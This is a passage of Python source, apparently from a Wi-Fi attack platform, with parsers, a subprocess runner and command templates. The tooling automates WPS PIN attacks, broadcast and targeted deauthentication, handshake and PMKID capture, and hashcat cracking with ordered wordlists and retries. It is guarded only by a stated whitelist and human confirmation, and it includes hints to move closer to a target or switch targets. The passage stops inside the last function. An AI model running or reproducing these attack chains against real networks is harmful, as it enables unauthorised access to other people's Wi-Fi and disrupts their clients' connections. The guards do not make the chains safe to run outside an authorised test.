"""platform-complete-v1 Attack chains — subprocess templates, guarded by scope + human confirm.

Nothing here runs an attack on its own. Callers must:
  1. pass Scope.check() (BSSID in whitelist), and
  2. have a human confirm the target before queueing.
Demo mode never starts a subprocess.

Chains (v0.2):
  - WPS: reaver Pixie-Dust (verified: PIN succeeded on own AP).
  - WPS -p (v0.4.11): reaver with a known 8-digit PIN retrieves
    the PSK (proven manually on asus3000 2026-11-24: M1-M7,
    'Pin cracked in 33 seconds'). PIN via masked dialog only;
    PIN/PSK never reach the log, audit, or tasks.db.
  - Handshake: airodump capture + aireplay deauth (broadcast or
    per-station) + handshake validation + hashcat.
    Hashcat: `hashcat -m 22000 <file>.hc22000 ~/sage.policy.txt -w 3`
    (no sudo; -m 22000 needs .hc22000, NOT .cap; rockyou already
    exhausted 2026-11-13 — NEVER re-run rockyou.)
  - Deauth backend choice (Airgorah port, 2026-12-02): Airgorah's
    deauth window lets the user pick the backend — aireplay-ng
    (default) or mdk4 — and deauth all clients (broadcast) by
    default. mdk4 d-mode syntax verified against the Debian /
    Ubuntu mdk4 manpage (mdk4 <iface> d -B <bssid> -c <chan>
    [-S <station> | -b <clients-file>]). mdk4 runs until killed
    (the runner timeout bounds it, like airodump); aireplay sends
    a fixed count and exits. mdk4 absent -> fall back to
    aireplay-ng, never fail the deauth chain for that.
  - PMKID (new in v0.2): hcxdumptool capture + hcxpcapngtool convert
    to .hc22000 + hashcat. Only if both tools are present.
    Whether an AP yields a PMKID is proven ONLY by a capture
    attempt, never by scanning — there is no scan-time PMKID
    detection here (Airgorah v0.9.0 lists PMKID "detection", but
    that is its own solicitation workflow; our chain reports the
    capture result explicitly instead of guessing from a scan).

Progress parsers are pure functions over tool output lines, so they
are unit-testable without hardware. Failure reasons map to a next
step; 'wordlist exhausted' never means 'try rockyou'.

v0.4.15 hopping (2026-11-29): airodump_hop_command() added for the
live scan only — no --channel, so airodump-ng hops all channels.
Attack chains (handshake / WPS / PMKID) still pin the target AP's
own channel and are unchanged.
"""
from __future__ import annotations

import codecs
import csv
import io
import os
import re
import select
import shutil
import signal
import subprocess
import threading
import time

# --- constants (verified on the user's Kali) ---------------------------
WORDLIST = os.path.expanduser("~/sage.policy.txt")
HASHCAT_CMD = ["hashcat", "-m", "22000"]  # + [hc22000, wordlist, "-w", "3"]
MONITOR_IFACE = "wlan1mon"
# PMKID capture interface (NOT the monitor interface): hcxdumptool
# enables monitor mode on the interface itself via ioctl() and its
# manpage warns explicitly — "do not run hcxdumptool on logical
# (NETLINK) interfaces (monx, wlanxmon)" / "may not work as expected
# on virtual NETLINK interfaces". The platform's physical attack
# card is wlan1 (see nic.auto_select_interfaces); the monitor
# interface wlan1mon is a virtual interface built on top of it.
# Passing wlan1mon here is the likely reason the in-platform PMKID
# chain never produced a capture. Callers must pass the attack
# interface explicitly; this default only guards direct calls.
PMKID_IFACE = "wlan1"
# No 8-minute rule on this platform (2026-11-20 13:53 correction):
# no per-task deadline, no auto-stop. Any subprocess timeout is
# passed in explicitly by the caller / user, never hardcoded to 480.
# Hashcat's verified run took 1m38s on sage.policy.txt; the 3-min
# window is a measured fact, not a platform deadline.


# --- attack-persist-v1: persistence policy (pure, testable) -----------
# Retry ceilings per auto-chain step. PMKID/handshake captures are
# minutes each, so 2 rounds; Pixie association is cheap to re-try
# after radio recovery, so 3. Default PIN / PIN brute are already
# exhaustive loops and are not re-run wholesale.
RETRY_LIMITS = {"PMKID": 2, "Pixie": 3, "握手": 2}
# Kinds that must never be retried: success, user/Kill-Switch stop,
# WPS locked/rate-limited (retrying only extends the lock), and
# hash_exhausted (a hash WAS captured; re-capturing changes nothing).
NON_RETRY_KINDS = {"cracked", "cancelled", "wps_locked",
                   "wps_rate_limited", "hash_exhausted",
                   "wps_pin_only", "radio_fail"}
HANDSHAKE_WINDOW_S = 300          # attack-persist-v1: was 180
CLIENT_CHECK_INTERVAL_S = 15      # attack-persist-v1: recheck clients
DEAUTH_MIN_INTERVAL_S = 45        # attack-persist-v1: deauth spacing
SIGNAL_WEAK_DBM = -80             # attack-persist-v1: weak threshold


def retry_decision(step: str, attempt: int, kind: str) -> tuple[bool, str]:
    """attack-persist-v1: should `step` run another round?

    attempt is the round just finished (1-based)."""
    if kind in NON_RETRY_KINDS:
        return False, f"{kind} 不重试"
    limit = RETRY_LIMITS.get(step, 1)
    if attempt >= limit:
        return False, f"已达重试上限 {limit} 轮"
    return True, f"第 {attempt} 轮未成，准备第 {attempt + 1}/{limit} 轮"


def clients_for_bssid(stations, bssid: str) -> list[dict]:
    """attack-persist-v1: stations associated to the target AP.

    (not associated) / broadcast rows from airodump CSV are not
    clients of this AP and must not trigger deauth."""
    want = (bssid or "").strip().upper()
    out = []
    for st in stations or []:
        if str(st.get("bssid", "")).strip().upper() == want and want:
            out.append(st)
    return out


def signal_warning(power) -> str:
    """attack-persist-v1: weak-signal warning text, '' if fine."""
    try:
        dbm = int(float(power))
    except (TypeError, ValueError):
        return ""
    if dbm and dbm <= SIGNAL_WEAK_DBM:
        return (f"信号警告：{dbm}dBm 很弱（≤{SIGNAL_WEAK_DBM}dBm），"
                "关联/deauth 可能无回应，建议换位置靠近目标再跑；"
                "继续跑也大概率白等。")
    return ""


_CONCLUSION_KIND = {
    "cracked": "成功", "cancelled": "取消", "wps_locked": "被锁定",
    "wps_rate_limited": "被限速", "timeout": "超时",
    "hash_exhausted": "抓到 hash 但词表穷举",
    "assoc_fail": "关联失败", "radio_fail": "射频未就绪",
    "exception": "异常", "failed": "未抓到/未破解",
    "wps_pin_only": "只得到 PIN",
}


def step_conclusion(step: str, outcome: dict, attempt: int = 1,
                    limit: int = 1) -> str:
    """attack-persist-v1: one clean conclusion line per step round."""
    kind = str(outcome.get("kind", "failed"))
    verdict = _CONCLUSION_KIND.get(kind, kind)
    note = redact_line(str(outcome.get("note", "")))
    return (f"结论：{step} 第 {attempt}/{limit} 轮 → {verdict}"
            f"（{note}）")


# attack-persist-v1: existing wordlists only, small/room-pattern
# first, giant lists last. No mask brute force is added here.
WORDLIST_CANDIDATES = (
    ("房间规律小词表", "~/room_wordlist.txt"),
    ("房间规律小词表", "/media/data/aitools/room_wordlist.txt"),
    ("sage.policy", "~/sage.policy.txt"),
    ("hashmob 大词表", "/media/data/wordlists/hashmob.net_2025.user.found"),
    ("weakpass_4 大词表", "/media/data/wordlists/weakpass_4.txt"),
)


def wordlist_candidates(exists=None) -> list[dict]:
    """attack-persist-v1: ordered existing wordlists, de-duplicated."""
    exists = exists or os.path.exists
    out, seen = [], set()
    for label, raw in WORDLIST_CANDIDATES:
        path = os.path.expanduser(raw)
        if path in seen or not exists(path):
            continue
        seen.add(path)
        out.append({"label": label, "path": path})
    return out


FAIL_NEXT_STEP = {
    "no_handshake": "未抓到握手：确认客户端在线且有流量，重新 deauth 后再抓一次",
    "wps_locked": "WPS 已锁定：改走握手 + hashcat，不要反复打 PIN",
    "signal_weak": "信号太弱（如 22-24dBm）：换位置靠近目标，不要盲跑",
    "wordlist_exhausted": "密码不在 sage.policy.txt：不要重跑 rockyou（已穷举 0/1），换目标或等新词表",
    "timeout": "子进程超时被手动停止：记录现场，下一轮再试",
    "out_of_scope": "越界拒绝：目标不在约定白名单，立即停止",
    "channel_fail": "换信道失败：不要在错信道上盲跑，先看 iw dev wlan1mon info 的 PASS/FAIL",
    "no_pmkid_tool": "PMKID 工具缺失：未装 hcxdumptool / hcxpcapngtool，改走握手链",
    "no_handshake_tool": "握手校验工具缺失：未装 aircrack-ng / tshark，跳过校验直接跑 hashcat",
    "no_mdk4": "mdk4 未装：deauth 已回落 aireplay-ng；要装 mdk4 可 apt install mdk4",
}


# --- progress parsers (pure, testable) ---------------------------------
def parse_reaver_line(line: str) -> dict:
    """Reaver output: '[+] ... 42.5% complete', PIN attempts, WPS locked."""
    out: dict = {}
    m = re.search(r"(\d+(?:\.\d+)?)\s*%\s*complete", line)
    if m:
        out["progress"] = float(m.group(1))
    m = re.search(r"(\d+)\s*/\s*(\d+)\s+PIN", line)
    if m:
        out["pin_attempt"] = int(m.group(1))
    # platform-complete-v1: distinguish association failure and
    # rate limiting from a genuinely locked WPS registrar; the old
    # test called every transaction failure "locked", which made
    # the auto chain skip/keep steps for the wrong reason.
    low = line.lower()
    if "failed to associate" in low or "receive timeout" in low:
        out["assoc_fail"] = True
    if "rate limit" in low or "wsc nack" in low or "delaying" in low:
        out["rate_limited"] = True
    if ("wps locked" in low or "ap rate limiting" in low
            or "registrar locked" in low or "locked state" in low):
        out["locked_hint"] = True
    m = re.search(r"WPS PIN:\s*'(\d+)'", line)
    if m:
        out["pin"] = m.group(1)
    m = re.search(r"WPA PSK:\s*'([^']+)'", line)
    if m:
        out["psk"] = m.group(1)
    return out


def validate_wps_pin(pin: str) -> bool:
    """Known-PIN format check for WPS -p (v0.4.11).

    Format only: exactly 8 digits. Raises ValueError otherwise
    (the GUI shows the message in the dialog; reaver itself
    validates the checksum, never re-implemented here).
    """
    if not isinstance(pin, str) or not re.fullmatch(r"\d{8}", pin):
        raise ValueError("WPS -p 需要 8 位数字 PIN")
    return True


def redact_line(line: str) -> str:
    """platform-complete-v1: mask credentials in ANY tool line.

    Covers reaver Trying pin / WPS PIN / WPA PSK (including a
    truncated closing quote), hashcat cracked lines
    (WPA*02*...:<psk>), and generic password assignments. Applied
    to every log callback and again before evidence packs are
    written, so a PSK cannot reach log/evidence through any chain.
    """
    line = re.sub(r'(Trying pin\s*")[^"]*("?)', r"\1********\2", line)
    line = re.sub(r"(WPS PIN:\s*')[^']*('?)", r"\1********\2", line)
    line = re.sub(r"(WPA PSK:\s*')[^']*('?)", r"\1********\2", line)
    line = re.sub(r"(WPA\*\d{2}\*[^:]*:).+$", r"\1********", line)
    line = re.sub(r"(?i)\b(password|psk|pin)(\s*[:=]\s*)\S+",
                  r"\1\2********", line)
    return line


def redact_reaver_line(line: str) -> str:
    """Back-compat alias; platform-complete-v1 uses redact_line."""
    return redact_line(line)


def parse_hashcat_line(line: str) -> dict:
    """Hashcat status lines: Status, Recovered, Progress, Speed, Time.

    Also extracts the recovered PSK from a cracked-hash line
    (`WPA*02*<hash-fields>:<password>`, the format hashcat prints
    for a cracked hash and `hashcat --show` prints from the
    potfile). Before this, no parser ever looked for that line, so
    a hashcat success reported only 'Recovered (1, 1)' and the PSK
    itself was lost — unlike the WPS paths, which store it in
    memory for the task-detail dialog. The hash part contains no
    ':', so the password is everything after the first ':' (a ':'
    inside the password itself is preserved).
    """
    out: dict = {}
    m = re.search(r"Status\.+:\s*(\w+)", line)
    if m:
        out["status"] = m.group(1)
    m = re.search(r"Recovered\.+:\s*(\d+)/(\d+)", line)
    if m:
        out["recovered"] = (int(m.group(1)), int(m.group(2)))
    m = re.search(r"Progress\.+:\s*(\d+)/(\d+)\s*\(([\d.]+)%\)", line)
    if m:
        out["progress"] = (int(m.group(1)), int(m.group(2)), float(m.group(3)))
    # Was `Speed\.#\d+\.?+:` — that allows at most one '.' before
    # the ':', but hashcat prints `Speed.#1.........:`, so speed
    # never parsed (always {}). `\.+` matches the real run of dots.
    m = re.search(r"Speed\.#\d+\.+:\s*([\d.]+)\s*(\S+)", line)
    if m:
        out["speed"] = f"{m.group(1)} {m.group(2)}"
    m = re.search(r"Time\.Estimated\.+:\s*(.+)", line)
    if m:
        out["eta"] = m.group(1).strip()
    m = re.search(r"Time\.Started\.+:\s*(.+)", line)
    if m:
        out["started"] = m.group(1).strip()
    if "Exhausted" in line:
        out["exhausted"] = True
    m = re.match(r"WPA\*\d{2}\*[^:]*:(.+)$", line.strip())
    if m and m.group(1):
        out["psk"] = m.group(1)
    return out


def parse_handshake_check(text: str) -> dict:
    """Parse handshake-validation output (aircrack-ng / tshark / cowpatty).

    Returns {'has_handshake': bool, 'count': int, 'tool': str}.
    aircrack-ng prints e.g. '1 handshake', tshark EAPOL lines count.
    Anything else is 'no handshake found' — never guess True.
    """
    m = re.search(r"(\d+)\s+handshake", text, re.IGNORECASE)
    if m:
        n = int(m.group(1))
        return {"has_handshake": n > 0, "count": n, "tool": "aircrack-ng"}
    eapol = len(re.findall(r"EAPOL|eapol|Key \(Message \d of 4\)", text))
    if eapol:
        return {"has_handshake": eapol >= 2, "count": eapol, "tool": "tshark"}
    if "No handshake" in text or "0 handshake" in text:
        return {"has_handshake": False, "count": 0, "tool": "aircrack-ng"}
    return {"has_handshake": False, "count": 0, "tool": "unknown"}


def validate_handshake_file(path: str, bssid: str = "") -> dict:
    """Validate a .cap/.hc22000 file if a checker tool exists.

    Returns {'checked': bool, 'has_handshake': bool|None,
             'tool': str, 'reason': str}.
    checked=False means '未校验，工具缺失' — the caller logs that
    and continues to hashcat only for .hc22000 files.
    """
    if not path or not os.path.exists(path):
        return {"checked": False, "has_handshake": None, "tool": "none",
                "reason": f"文件不存在：{path}"}
    if path.endswith(".hc22000"):
        # A .hc22000 file is only valid if it actually holds a
        # WPA* hash line. The old code returned has_handshake=True
        # for ANY existing .hc22000 — including a 0-byte file from
        # a failed hcxpcapngtool run — so the chain went on to run
        # hashcat on an empty file and reported the resulting
        # failure as 'hashcat 未破解', hiding the real cause.
        try:
            want = re.sub(r"[^0-9A-Fa-f]", "", bssid or "").lower()
            with open(path, "r", encoding="utf-8", errors="replace") as fh:
                for raw in fh:
                    line = raw.strip()
                    if line.startswith("WPA*"):
                        # platform-complete-v1: verify the hash is
                        # for the locked target, not a neighbour.
                        # WPA*02*mic*ver*mac_ap*mac_sta*essid*...
                        fields = line.split("*")
                        mac_ap = fields[4].lower() if len(fields) > 4 else ""
                        if want and mac_ap and mac_ap != want:
                            return {"checked": True,
                                    "has_handshake": False,
                                    "tool": "hc22000",
                                    "reason": f".hc22000 的 AP MAC {mac_ap} 与目标 {want} 不符"}
                        return {"checked": True, "has_handshake": True,
                                "tool": "hc22000",
                                "reason": ".hc22000 文件含有效 WPA* 握手行"
                                          + ("（BSSID 已核）" if want else "")}
        except OSError as exc:
            return {"checked": False, "has_handshake": None, "tool": "hc22000",
                    "reason": f".hc22000 文件无法读取：{exc}"}
        return {"checked": True, "has_handshake": False, "tool": "hc22000",
                "reason": ".hc22000 文件无有效 WPA* 握手行（转换未产出握手）"}
    tool = None
    cmd: list[str] = []
    if shutil.which("aircrack-ng"):
        tool, cmd = "aircrack-ng", ["aircrack-ng", path]
    elif shutil.which("tshark"):
        tool, cmd = "tshark", ["tshark", "-r", path, "-Y", "eapol"]
    else:
        return {"checked": False, "has_handshake": None, "tool": "none",
                "reason": "未校验，工具缺失：未装 aircrack-ng / tshark"}
    try:
        out = subprocess.run(cmd, capture_output=True, text=True,
                             stdin=subprocess.DEVNULL, timeout=30)
        parsed = parse_handshake_check(out.stdout + out.stderr)
        parsed["checked"] = True
        parsed["reason"] = f"{tool} 校验完成"
        return parsed
    except (subprocess.TimeoutExpired, OSError) as exc:
        return {"checked": False, "has_handshake": None, "tool": tool,
                "reason": f"校验失败：{exc}"}


def parse_airodump_csv(text: str) -> tuple[list[dict], list[dict]]:
    """Parse airodump-ng -w CSV text. Returns (aps, stations)."""
    aps: list[dict] = []
    stations: list[dict] = []
    section = None
    reader = csv.reader(io.StringIO(text))
    for row in reader:
        if not row:
            continue
        head = row[0].strip()
        if head == "BSSID":
            section = "ap"
            continue
        if head == "Station MAC":
            section = "station"
            continue
        if section == "ap" and len(row) >= 14:
            aps.append({
                "bssid": row[0].strip().upper(), "first_seen": row[1].strip(),
                "last_seen": row[2].strip(), "channel": row[3].strip(),
                "privacy": row[5].strip(), "cipher": row[6].strip(),
                "auth": row[7].strip(), "power": row[8].strip(),
                "beacons": row[9].strip(), "data": row[10].strip(),
                "ssid": row[13].strip(),
            })
        elif section == "station" and len(row) >= 6:
            stations.append({
                "mac": row[0].strip().upper(), "first_seen": row[1].strip(),
                "last_seen": row[2].strip(), "power": row[3].strip(),
                "packets": row[4].strip(), "bssid": row[5].strip().upper(),
                "probed": row[6].strip() if len(row) > 6 else "",
            })
    return aps, stations


def _num(value, default: float = 0.0) -> float:
    try:
        return float(value)
    except (TypeError, ValueError):
        return default


def sort_devices(devices: list[dict], key: str, reverse: bool = False) -> list[dict]:
    """Sort device rows for the GUI (pure, testable). Keys: signal/packets/mac."""
    if key == "signal":
        return sorted(devices, key=lambda d: _num(d.get("power")), reverse=not reverse)
    if key == "packets":
        return sorted(devices, key=lambda d: _num(d.get("packets")), reverse=True)
    if key == "mac":
        return sorted(devices, key=lambda d: str(d.get("mac", "")), reverse=reverse)
    return list(devices)


def sort_aps(aps: list[dict], key: str, reverse: bool = False) -> list[dict]:
    """Sort AP rows (pure, testable). Keys: signal/channel/ssid."""
    if key == "signal":
        return sorted(aps, key=lambda a: _num(a.get("power")), reverse=not reverse)
    if key == "channel":
        return sorted(aps, key=lambda a: _num(a.get("channel")), reverse=reverse)
    return sorted(aps, key=lambda a: str(a.get("ssid", "")), reverse=reverse)


def classify_failure(reason_key: str) -> str:
    return FAIL_NEXT_STEP.get(reason_key, "未知失败：看日志原文，再决定下一步")


# --- subprocess runner ---------------------------------------------------
class ChainRunner:
    """platform-complete-v1: one subprocess, cancel-safe.

    A per-task cancel Event is checked before spawn and in the
    read loop; stop() is idempotent, thread-safe, kills the whole
    process group (SIGTERM, then SIGKILL + wait), and closes
    stdout. run() returns stopped=True when cancellation, not the
    tool, ended the run — callers must not report that as a tool
    failure or spawn the next step.
    """

    def __init__(self, log_cb=None, progress_cb=None, cancel=None):
        self.proc: subprocess.Popen | None = None
        self.log_cb = log_cb or (lambda line: None)
        self.progress_cb = progress_cb or (lambda parsed: None)
        self.cancel = cancel or threading.Event()
        self._lock = threading.Lock()
        self._stopped = False
        self._pgid: int | None = None
        # platform-complete-v1 watchdog state
        self.watchdog_tripped = ""
        self._assoc_fails = 0
        self._run_started = 0.0
        self._saw_progress = False

    @property
    def stopped(self) -> bool:
        return self._stopped or self.cancel.is_set()

    def run(self, cmd: list[str], timeout_s: int,
            parser=None) -> dict:
        if self.cancel.is_set():
            self._stopped = True
            return {"rc": None, "timed_out": False, "stopped": True,
                    "parsed": {}}
        proc = subprocess.Popen(
            cmd, stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            start_new_session=True)
        with self._lock:
            self.proc = proc
            try:
                self._pgid = os.getpgid(proc.pid)
            except OSError:
                self._pgid = None
            already_stopped = self._stopped or self.cancel.is_set()
        if already_stopped:
            self.stop()
            return {"rc": proc.poll(), "timed_out": False,
                    "stopped": True, "parsed": {}}
        parsed: dict = {}
        timed_out = False
        self._run_started = time.monotonic()
        self._assoc_fails = 0
        self._saw_progress = False
        self.watchdog_tripped = ""
        assert proc.stdout is not None
        fd = proc.stdout.fileno()
        os.set_blocking(fd, False)
        decoder = codecs.getincrementaldecoder("utf-8")("replace")
        buf = ""
        deadline = time.monotonic() + timeout_s
        eof = False
        try:
            while True:
                if self.cancel.is_set() or self._stopped:
                    break
                # platform-complete-v1: no-progress watchdog —
                # 5 association failures, or 180s with no progress
                # at all (no beacon), soft-exits instead of
                # burning the full step timeout.
                if self._assoc_fails >= 5:
                    self.watchdog_tripped = "关联连续失败 5 次"
                    break
                if parser is not None and not self._saw_progress and \
                        time.monotonic() - self._run_started > 180:
                    self.watchdog_tripped = "180 秒无进展（未见 beacon/关联）"
                    break
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    timed_out = True
                    break
                if eof:
                    if proc.poll() is not None:
                        break
                    try:
                        proc.wait(timeout=min(remaining, 0.1))
                    except subprocess.TimeoutExpired:
                        pass
                    continue
                try:
                    rlist, _, _ = select.select(
                        [fd], [], [], min(remaining, 0.1))
                except OSError:
                    continue
                if not rlist:
                    if proc.poll() is not None and not buf:
                        # Child exited; one last non-blocking read
                        # happens via select/EOF, avoid busy loop.
                        try:
                            chunk = os.read(fd, 65536)
                        except OSError:
                            chunk = b""
                        if not chunk:
                            break
                        buf += decoder.decode(chunk)
                    continue
                try:
                    chunk = os.read(fd, 65536)
                except BlockingIOError:
                    continue
                except OSError:
                    eof = True
                    continue
                if not chunk:
                    eof = True
                    continue
                buf += decoder.decode(chunk)
                if "\n" not in buf and len(buf) > 1_000_000:
                    line, buf = buf[:1_000_000], buf[1_000_000:]
                    self._emit_line(line, parser, parsed)
                    continue
                while "\n" in buf:
                    line, buf = buf.split("\n", 1)
                    self._emit_line(line, parser, parsed)
            if buf:
                self._emit_line(buf, parser, parsed)
        finally:
            stopped = self.cancel.is_set() or self._stopped
            if timed_out or stopped or proc.poll() is None:
                self.stop()
            else:
                try:
                    proc.wait(timeout=5)
                except Exception:
                    self.stop()
            try:
                if proc.stdout is not None:
                    proc.stdout.close()
            except Exception:
                pass
            with self._lock:
                if self.proc is proc:
                    self.proc = None
                self._pgid = None
        return {"rc": proc.poll(), "timed_out": timed_out,
                "stopped": bool(stopped and not self.watchdog_tripped),
                "watchdog": self.watchdog_tripped,
                "parsed": parsed}

    def _emit_line(self, line: str, parser, parsed: dict) -> None:
        line = line.rstrip("\r")
        self.log_cb(redact_line(line))
        if parser:
            new = parser(line)
            if new:
                if new.get("assoc_fail"):
                    self._assoc_fails += 1
                if any(k in new for k in
                       ("progress", "pin_attempt", "pin", "psk",
                        "recovered", "status")):
                    self._saw_progress = True
                parsed.update(new)
                self.progress_cb(dict(parsed))

    def stop(self) -> None:
        with self._lock:
            self._stopped = True
            proc, pgid = self.proc, self._pgid
        if proc is None:
            return
        if proc.poll() is None:
            try:
                if pgid is not None:
                    os.killpg(pgid, signal.SIGTERM)
                else:
                    proc.terminate()
            except OSError:
                pass
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                try:
                    if pgid is not None:
                        os.killpg(pgid, signal.SIGKILL)
                    else:
                        proc.kill()
                except OSError:
                    pass
                try:
                    proc.wait(timeout=3)
                except Exception:
                    pass


class ParallelRunner:
    """platform-complete-v1: radio mutex + cancel registry.

    One radio, one radio task: MAX_PARALLEL is 1. The slot is
    reserved synchronously on the main thread before the worker
    starts. stop_all() sets every cancel Event and stops every
    registered runner (main + side threads) but does NOT clear
    the registry — only the worker's finally unregisters, so a
    stopped task can never spawn its next step unnoticed.
    """
    MAX_PARALLEL = 1

    def __init__(self):
        self._lock = threading.Lock()
        self.runners: dict[int, ChainRunner] = {}
        self._cancels: dict[int, threading.Event] = {}
        self._side: dict[int, set] = {}

    def can_start(self) -> bool:
        with self._lock:
            return len(self.runners) < self.MAX_PARALLEL

    def active_count(self) -> int:
        with self._lock:
            return len(self.runners)

    def register(self, task_id: int, runner: ChainRunner,
                 cancel=None) -> bool:
        with self._lock:
            if task_id not in self.runners and \
                    len(self.runners) >= self.MAX_PARALLEL:
                return False
            self.runners[task_id] = runner
            self._cancels[task_id] = cancel or runner.cancel
            self._side.setdefault(task_id, set())
            return True

    def attach(self, task_id: int, runner: ChainRunner) -> bool:
        """Register a side runner (deauth/hashcat --show/manual)."""
        with self._lock:
            if task_id not in self.runners:
                return False
            self._side.setdefault(task_id, set()).add(runner)
            return True

    def detach(self, task_id: int, runner: ChainRunner) -> None:
        with self._lock:
            self._side.get(task_id, set()).discard(runner)

    def cancel_event(self, task_id: int):
        with self._lock:
            return self._cancels.get(task_id)

    def is_cancelled(self, task_id: int) -> bool:
        ev = self.cancel_event(task_id)
        return bool(ev and ev.is_set())

    def unregister(self, task_id: int) -> None:
        with self._lock:
            self.runners.pop(task_id, None)
            self._cancels.pop(task_id, None)
            self._side.pop(task_id, None)

    def stop_all(self) -> None:
        with self._lock:
            cancels = list(self._cancels.values())
            runners = list(self.runners.values())
            for side in self._side.values():
                runners.extend(side)
        for ev in cancels:
            ev.set()
        for runner in runners:
            runner.stop()


# --- command templates (scope-checked by caller, never run blind) -------
def wps_command(bssid: str, channel: str, iface: str = MONITOR_IFACE) -> list[str]:
    return ["reaver", "-i", iface, "-b", bssid, "-c", str(channel),
            "-K", "1", "-vv"]


# attack-core-v1: common factory-default WPS PINs (checksum-valid),
# tried before online PIN brute force — wifite/airgeddon order.
DEFAULT_WPS_PINS = ["12345670", "00000000", "11111115",
                    "22222220", "99999995", "01234565"]


def wps_brute_command(bssid: str, channel: str,
                      iface: str = MONITOR_IFACE) -> list[str]:
    """attack-core-v1: online WPS PIN brute force (no -K Pixie).

    11,000 effective combinations; hours on a responsive AP,
    useless once the AP locks WPS — the chain runs it last.
    """
    return ["reaver", "-i", iface, "-b", bssid, "-c", str(channel),
            "-d", "2", "-T", "1", "-vv"]


def injection_test_command(iface: str = MONITOR_IFACE,
                           bssid: str = "") -> list[str]:
    """platform-complete-v1: directed injection test vs target."""
    cmd = ["aireplay-ng", "--test", "--ignore-negative-one"]
    if bssid:
        cmd += ["-a", bssid]
    cmd.append(iface)
    return cmd


def parse_injection_output(text: str) -> tuple[bool, str]:
    """platform-complete-v1: parse REAL aireplay-ng --test output.

    Real output ends e.g. '30/30: 100%' plus 'Injection is
    working!' — there is no 'ACKs' word (the old parser therefore
    failed every real run / passed none). Accepts the legacy
    '30/30 ACKs' form too. No result line = fail-closed.
    """
    text = text or ""
    m = re.search(r"(\d+)\s*/\s*(\d+)\s*(?::\s*(\d+)\s*%|ACKs)", text)
    if m:
        got, total = int(m.group(1)), int(m.group(2))
        if got > 0 and "Injection is working" in text:
            return True, f"注入正常（{got}/{total}）"
        if got > 0 and m.group(3) and int(m.group(3)) > 0:
            return True, f"注入正常（{got}/{total}，{m.group(3)}%）"
        return False, (f"注入无回应（{got}/{total}）：网卡可能只收不发，"
                       "拔插 USB 网卡或换信道重建监听口后再试")
    if "Injection is working" in text:
        return True, "注入正常"
    return False, ("注入测试无结果（fail-closed）：确认监听口就绪、"
                   "目标在范围内，拔插 USB 网卡后再试")


def wps_pin_command(bssid: str, channel: str, pin: str,
                    iface: str = MONITOR_IFACE) -> list[str]:
    """WPS -p: known PIN retrieves the PSK (v0.4.11).

    Proven manually on asus3000 2026-11-24: full M1-M7 exchange,
    'Pin cracked in 33 seconds', WPA PSK retrieved — while
    Pixie-Dust failed on the same AP 4 times. No -K 1, no Pixie.
    The PIN is never logged: callers must pass the command to the
    runner without printing it, and must redact reaver's output
    lines (see redact_reaver_line) before they reach the GUI log.
    """
    if not validate_wps_pin(pin):
        raise ValueError("WPS -p 需要 8 位数字 PIN")
    return ["reaver", "-i", iface, "-b", bssid, "-c", str(channel),
            "-p", pin, "-vv"]


def airodump_command(channel: str, prefix: str, iface: str = MONITOR_IFACE) -> list[str]:
    # Live scan only needs the CSV summary; keep it csv-only.
    return ["airodump-ng", "--channel", str(channel), "--ignore-negative-one",
            "--write", prefix, "--output-format", "csv", iface]


def airodump_hop_command(prefix: str, iface: str = MONITOR_IFACE) -> list[str]:
    """Live scan with full-channel hopping (v0.4.15).

    No --channel: airodump-ng hops all channels by default when no
    --channel is given. LIVE SCAN ONLY — attack chains
    (handshake_capture_command / wps_command / pmkid_capture_command)
    still pin the target AP's own channel, because an attack runs
    on the target's channel. Do not use this for any attack chain.
    """
    # platform-complete-v1: --band abg so 5GHz APs are not missed.
    return ["airodump-ng", "--ignore-negative-one", "--band", "abg",
            "--write", prefix, "--output-format", "csv", iface]


# capture-concurrent-v1: BSSID-filtered handshake capture.
def handshake_capture_command(channel: str, prefix: str,
                              iface: str = MONITOR_IFACE,
                              bssid: str = "") -> list[str]:
    """airodump for the handshake chain (v0.4.7).

    MUST include pcap: --output-format csv writes only the .csv
    summary and no .cap, so a handshake capture built on
    airodump_command can never produce the -01.cap the chain reads.
    capture-concurrent-v1: --bssid filters to the target AP only;
    whole-channel capture flooded the log (1801 lines dropped,
    Kali 2026-12-12) and buried the target's frames.
    """
    cmd = ["airodump-ng", "--channel", str(channel), "--ignore-negative-one"]
    if bssid:
        cmd += ["--bssid", bssid]
    cmd += ["--write", prefix, "--output-format", "pcap,csv", iface]
    return cmd


def deauth_command(bssid: str, iface: str = MONITOR_IFACE) -> list[str]:
    # Broadcast deauth; wlan1 must stay connected to tune the radio.
    return ["aireplay-ng", "--deauth", "5", "-a", bssid,
            "--ignore-negative-one", iface]


def deauth_station_command(bssid: str, station_mac: str,
                           iface: str = MONITOR_IFACE) -> list[str]:
    """Per-station deauth: -c <station> targets one client only."""
    if not station_mac:
        raise ValueError("按设备 deauth 需要选中设备的 MAC")
    return ["aireplay-ng", "--deauth", "5", "-a", bssid,
            "-c", station_mac.upper(), "--ignore-negative-one", iface]


# --- deauth backend choice (Airgorah port, 2026-12-02) -------------------
# Airgorah's deauth window: backend aireplay-ng (default) or mdk4,
# clients selectable per checkbox, "Deauth all clients" broadcast
# by default, stoppable anytime. Syntax below is from the Debian /
# Ubuntu mdk4 manpage (mdk4 <iface> d ...), NOT guessed:
#   d mode: "Sends deauthentication and disassociation packets to
#   stations ... to disconnect all clients from an AP."
#   -B <bssid>  target AP; -E <essid> target ESSID;
#   -S <mac>    one station; -b <file> file of MACs to attack;
#   -c <chan>   channel (single channel pins it — the manpage's
#               -c is a channel list; 'h' means hop all 14).
# mdk4 d mode runs until killed (no packet count), so the caller
# bounds it with the runner timeout exactly like airodump capture;
# aireplay sends 5 and exits on its own.
DEAUTH_BACKENDS = ("aireplay-ng", "mdk4")


def deauth_backend_available(backend: str) -> tuple[bool, str]:
    """Is this deauth backend installed? (shutil.which, no run)."""
    if backend not in DEAUTH_BACKENDS:
        return False, f"未知 deauth 后端：{backend}"
    if shutil.which(backend):
        return True, f"{backend} 可用"
    return False, f"{backend} 未装"


def mdk4_deauth_command(bssid: str, channel: str,
                        stations: list[str] | None = None,
                        clients_file: str | None = None,
                        iface: str = MONITOR_IFACE) -> list[str]:
    """mdk4 deauth (mode d). stations None/empty = broadcast (all
    clients of the AP); one station = -S <mac>; several = -b file
    (caller writes it with write_deauth_clients_file first)."""
